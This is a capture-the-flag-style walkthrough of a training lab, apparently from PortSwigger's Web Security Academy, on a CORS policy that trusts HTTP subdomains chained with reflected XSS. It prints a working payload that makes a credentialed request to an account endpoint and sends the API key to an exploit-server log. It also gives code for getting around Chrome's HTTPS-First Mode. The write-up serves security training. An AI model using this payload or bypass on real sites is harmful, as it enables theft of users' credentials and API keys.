# CORS Lab 3: CORS Vulnerability with Trusted Insecure Protocols

**Difficulty:** Practitioner  
**Category:** Cross-Origin Resource Sharing (CORS)

## Lab Description

This lab has an insecure CORS configuration where the trust policy includes all subdomains — including those served over HTTP. The stock checker at `http://stock.<lab-id>.web-security-academy.net` is HTTP-only and contains a reflected XSS vulnerability in the `productId` parameter.

## Vulnerability

The `/accountDetails` endpoint returns CORS headers that trust any subdomain:
```
Access-Control-Allow-Origin: http://stock.<lab-id>.web-security-academy.net
Access-Control-Allow-Credentials: true
```

The stock subdomain reflects the `productId` parameter unescaped in a 400 error response:
```html
<h4>ERROR</h4>Invalid product ID: <script>alert(1)</script>
```

## Attack Chain

1. Exploit page opens the HTTP stock subdomain in a popup window via `window.open()`
2. The injected `<script>` in `productId` runs on the HTTP stock page
3. XHR to `/accountDetails` with `withCredentials: true` succeeds because the HTTP stock origin is trusted
4. API key is exfiltrated to the exploit server log

## Chrome HTTPS-First Mode Bypass

Modern Chrome (v115+) blocks `window.location = "http://..."` navigation from HTTPS pages by upgrading to HTTPS first (interstitial if HTTPS fails). The bypass is two-pronged:

**Primary**: `window.open("http://...")` opens the HTTP URL in a **new browsing context**, which Chrome's HTTPS-First Mode does not intercept the same way as same-tab navigation.

**Fallback (race condition)**: If the popup was blocked or redirected, the payload navigates the popup to `/exploit?race`. This branch uses an **iframe history race**:
- Creates an iframe navigating between two `/exploit` URLs
- Simultaneously triggers `location = xssUrl` (HTTP nav) and `iframe.history.back()`
- The overlapping navigation events race against Chrome's HTTPS upgrade check, allowing the HTTP page to load before the interstitial kicks in

## Exploit Payload

```html
<script>
    var xss = "http://stock.<lab-id>.web-security-academy.net/?productId=4<script>var req = new XMLHttpRequest(); req.onload = reqListener; req.open('get','https://<lab-id>.web-security-academy.net/accountDetails',true); req.withCredentials = true;req.send();function reqListener() {location='https://<exploit-server>/log?key='%2bthis.responseText; };%3c/script>&storeId=1";

    if (window == top && location.search == '?race') {
        // Fallback: iframe history race to bypass HTTPS-first interstitial
        var f = document.createElement('iframe');
        f.src = '/exploit?a';
        document.documentElement.appendChild(f);
        onload = function() {
            setTimeout(function() {
                f.onload = function() {
                    f.onload = null;
                    location = xss;
                    f.contentWindow.history.back();
                };
                f.contentWindow.location = '/exploit?b';
            }, 50);
        };
    } else if (window == top) {
        // Primary: open HTTP URL in new popup (bypasses HTTPS-first on new windows)
        var w = window.open(xss);
        setTimeout(function() { w.location = '/exploit?race'; }, 3000);
    }
</script>
```

## Steps to Solve

1. Store the payload above on the exploit server (replace `<lab-id>` and `<exploit-server>`)
2. Deliver to victim
3. Check the access log for `GET /log?key=...` — URL-decode the value
4. Submit the `apikey` field from the JSON response

## Key Concepts

- CORS trusting HTTP origins opens the door to XSS-to-credential-theft even from "subdomains"
- Chrome's HTTPS-First Mode can be bypassed via `window.open()` for new windows
- Iframe history manipulation can create race conditions that bypass HTTPS upgrade checks
- `withCredentials: true` on XHR sends session cookies cross-origin when CORS allows it
